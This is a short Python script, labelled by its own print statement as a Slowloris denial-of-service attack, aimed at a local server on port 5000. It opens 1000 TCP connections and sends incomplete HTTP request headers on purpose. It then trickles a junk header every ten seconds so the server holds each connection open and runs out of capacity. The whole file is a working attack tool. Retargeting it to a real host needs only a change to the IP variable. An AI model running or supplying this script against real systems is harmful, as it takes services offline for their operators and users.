
import socket
import time
import random

target_ip = "127.0.0.1"
target_port = 5000
sockets = []

print("Starting Slowloris DoS... (Keep this running for 30+ seconds)")

# Open 1000 connections
for _ in range(1000):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(4)
        s.connect((target_ip, target_port))
        s.send("GET /?{} HTTP/1.1\r\n".format(random.randint(0, 2000)).encode("utf-8"))
        # We purposely DO NOT send the second \r\n so the server waits forever
        sockets.append(s)
    except socket.error:
        break

# Send 1 byte every 10 seconds to keep connections alive
while True:
    print(f"Keeping {len(sockets)} connections alive...")
    for s in list(sockets):
        try:
            s.send(f"X-a: {random.randint(1, 5000)}\r\n".encode("utf-8"))
        except socket.error:
            sockets.remove(s)
    time.sleep(10)
